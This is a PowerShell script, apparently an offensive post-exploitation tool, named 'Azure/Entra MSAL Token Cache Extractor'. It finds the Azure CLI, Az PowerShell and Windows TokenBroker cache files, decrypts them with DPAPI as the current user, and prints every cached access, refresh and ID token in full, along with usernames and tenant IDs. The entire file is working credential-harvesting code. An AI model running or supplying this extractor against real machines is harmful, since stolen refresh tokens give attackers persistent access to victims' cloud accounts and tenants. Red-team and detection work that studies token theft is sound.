function Invoke-AzureTokenCache {
    [CmdletBinding()]
    param()

    Add-Type -AssemblyName System.Security

    Write-Output "[*] Azure/Entra MSAL Token Cache Extractor (PowerShell)"
    Write-Output "[*] ===================================================="
    Write-Output ""

    $userProfile = $env:USERPROFILE
    $localAppData = $env:LOCALAPPDATA
    $found = $false

    $caches = @(
        @{ Path = "$userProfile\.azure\msal_token_cache.bin"; Source = "Azure CLI"; Encrypted = $true }
        @{ Path = "$userProfile\.azure\accessTokens.json"; Source = "Azure CLI (legacy)"; Encrypted = $false }
        @{ Path = "$userProfile\.Azure\msal.cache.cae"; Source = "Az PowerShell (CAE)"; Encrypted = $true }
        @{ Path = "$userProfile\.Azure\msal.cache.nocae"; Source = "Az PowerShell (no-CAE)"; Encrypted = $true }
    )

    foreach ($cache in $caches) {
        if (-not (Test-Path $cache.Path)) { continue }
        $found = $true
        Write-Output "[+] Found: $($cache.Path)"
        Write-Output "    Source: $($cache.Source)"

        try {
            if ($cache.Encrypted) {
                $encBytes = [System.IO.File]::ReadAllBytes($cache.Path)
                $decBytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
                    $encBytes, $null,
                    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                $json = [System.Text.Encoding]::UTF8.GetString($decBytes)
            }
            else {
                $json = [System.IO.File]::ReadAllText($cache.Path)
            }

            if ($cache.Source -eq "Azure CLI (legacy)") {
                Show-LegacyTokens $json
            }
            else {
                Show-MsalCache $json
            }
        }
        catch {
            Write-Output "    [-] Error: $_"
            Write-Output ""
        }
    }

    $wamDir = "$localAppData\Microsoft\TokenBroker\Cache"
    if (Test-Path $wamDir) {
        $tbresFiles = Get-ChildItem -Path $wamDir -Filter "*.tbres" -ErrorAction SilentlyContinue
        foreach ($tbres in $tbresFiles) {
            $found = $true
            Write-Output "[+] Found WAM cache: $($tbres.FullName)"
            try {
                $rawBytes = [System.IO.File]::ReadAllBytes($tbres.FullName)
                $text = $null

                try {
                    $decBytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
                        $rawBytes, $null,
                        [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                    $text = [System.Text.Encoding]::UTF8.GetString($decBytes)
                    Write-Output "    [*] DPAPI decryption succeeded"
                }
                catch {
                    $rawText = [System.Text.Encoding]::UTF8.GetString($rawBytes)
                    $isText = ($rawText.Length -gt 0) -and ($rawText -notmatch '[\x00-\x08\x0B\x0C\x0E-\x1F]')
                    if ($isText) {
                        $text = $rawText
                        Write-Output "    [*] Not DPAPI-encrypted, reading as plaintext"
                    }
                    else {
                        Write-Output "    [-] DPAPI decryption failed and file is not plaintext (AES-protected or wrong user context)"
                        Write-Output ""
                        continue
                    }
                }

                if ($text -match 'AccessToken|access_token') {
                    Show-MsalCache $text
                }
                else {
                    Write-Output "    [*] $($text.Length) chars (non-MSAL format)"
                    $preview = if ($text.Length -gt 500) { $text.Substring(0, 500) } else { $text }
                    Write-Output "    [*] Content: $($preview -replace '[\r\n]+', ' ')"
                    Write-Output ""
                }
            }
            catch {
                Write-Output "    [-] Error: $_"
                Write-Output ""
            }
        }
    }

    if (-not $found) {
        Write-Output "[-] No Azure/Entra token caches found."
        Write-Output "    Checked:"
        foreach ($cache in $caches) {
            Write-Output "      $($cache.Path)"
        }
        Write-Output "      $wamDir\*.tbres"
    }
}

function Show-MsalCache {
    param([string]$Json)

    try {
        $cache = $Json | ConvertFrom-Json
    }
    catch {
        Write-Output "    [-] Could not parse MSAL cache JSON"
        Write-Output ""
        return
    }

    if ($cache.AccessToken) {
        $tokens = $cache.AccessToken.PSObject.Properties
        if ($tokens.Count -gt 0) {
            Write-Output "    --- ACCESS TOKENs ($($tokens.Count)) ---"
            foreach ($entry in $tokens) {
                $t = $entry.Value
                Write-Output "    [ACCESS TOKEN]"
                if ($t.realm)           { Write-Output "      Tenant ID:    $($t.realm)" }
                if ($t.client_id)       { Write-Output "      Client ID:    $($t.client_id)" }
                if ($t.home_account_id) { Write-Output "      Home Account: $($t.home_account_id)" }
                if ($t.environment)     { Write-Output "      Environment:  $($t.environment)" }
                if ($t.target)          { Write-Output "      Scopes:       $($t.target)" }
                if ($t.cached_at)       { Write-Output "      Cached At:    $(ConvertFrom-UnixTime $t.cached_at)" }
                if ($t.expires_on)      { Write-Output "      Expires On:   $(ConvertFrom-UnixTime $t.expires_on)" }
                if ($t.secret)          { Write-Output "      Token:        $($t.secret)" }
                Write-Output ""
            }
        }
    }

    if ($cache.RefreshToken) {
        $tokens = $cache.RefreshToken.PSObject.Properties
        if ($tokens.Count -gt 0) {
            Write-Output "    --- REFRESH TOKENs ($($tokens.Count)) ---"
            foreach ($entry in $tokens) {
                $t = $entry.Value
                Write-Output "    [REFRESH TOKEN]"
                if ($t.client_id)       { Write-Output "      Client ID:    $($t.client_id)" }
                if ($t.home_account_id) { Write-Output "      Home Account: $($t.home_account_id)" }
                if ($t.environment)     { Write-Output "      Environment:  $($t.environment)" }
                if ($t.secret)          { Write-Output "      Token:        $($t.secret)" }
                Write-Output ""
            }
        }
    }

    if ($cache.IdToken) {
        $tokens = $cache.IdToken.PSObject.Properties
        if ($tokens.Count -gt 0) {
            Write-Output "    --- ID TOKENs ($($tokens.Count)) ---"
            foreach ($entry in $tokens) {
                $t = $entry.Value
                Write-Output "    [ID TOKEN]"
                if ($t.realm)           { Write-Output "      Tenant ID:    $($t.realm)" }
                if ($t.client_id)       { Write-Output "      Client ID:    $($t.client_id)" }
                if ($t.home_account_id) { Write-Output "      Home Account: $($t.home_account_id)" }
                if ($t.environment)     { Write-Output "      Environment:  $($t.environment)" }
                if ($t.secret)          { Write-Output "      Token:        $($t.secret)" }
                Write-Output ""
            }
        }
    }

    if ($cache.Account) {
        $accounts = $cache.Account.PSObject.Properties
        if ($accounts.Count -gt 0) {
            Write-Output "    --- ACCOUNTs ($($accounts.Count)) ---"
            foreach ($entry in $accounts) {
                $a = $entry.Value
                Write-Output "    [ACCOUNT]"
                if ($a.username)        { Write-Output "      Username:     $($a.username)" }
                if ($a.realm)           { Write-Output "      Tenant ID:    $($a.realm)" }
                if ($a.home_account_id) { Write-Output "      Home Account: $($a.home_account_id)" }
                if ($a.environment)     { Write-Output "      Environment:  $($a.environment)" }
                if ($a.authority_type)   { Write-Output "      Authority:    $($a.authority_type)" }
                Write-Output ""
            }
        }
    }
}

function Show-LegacyTokens {
    param([string]$Json)

    try {
        $tokens = $Json | ConvertFrom-Json
    }
    catch {
        Write-Output "    [-] Could not parse legacy cache JSON"
        Write-Output ""
        return
    }

    if ($tokens -isnot [System.Array]) { $tokens = @($tokens) }

    Write-Output "    --- Legacy Tokens ($($tokens.Count)) ---"
    foreach ($t in $tokens) {
        Write-Output "    [LEGACY TOKEN]"
        if ($t.userId)       { Write-Output "      User:          $($t.userId)" }
        if ($t._authority)   { Write-Output "      Authority:     $($t._authority)" }
        if ($t._clientId)    { Write-Output "      Client ID:     $($t._clientId)" }
        if ($t.resource)     { Write-Output "      Resource:      $($t.resource)" }
        if ($t.tokenType)    { Write-Output "      Token Type:    $($t.tokenType)" }
        if ($t.expiresOn)    { Write-Output "      Expires On:    $($t.expiresOn)" }
        if ($t.accessToken)  { Write-Output "      Access Token:  $($t.accessToken)" }
        if ($t.refreshToken) { Write-Output "      Refresh Token: $($t.refreshToken)" }
        Write-Output ""
    }
}

function ConvertFrom-UnixTime {
    param([string]$UnixStr)
    try {
        $unix = [long]$UnixStr
        $epoch = [DateTime]::new(1970, 1, 1, 0, 0, 0, [DateTimeKind]::Utc)
        $dt = $epoch.AddSeconds($unix)
        return "$($dt.ToString('yyyy-MM-dd HH:mm:ss')) UTC ($UnixStr)"
    }
    catch {
        return $UnixStr
    }
}
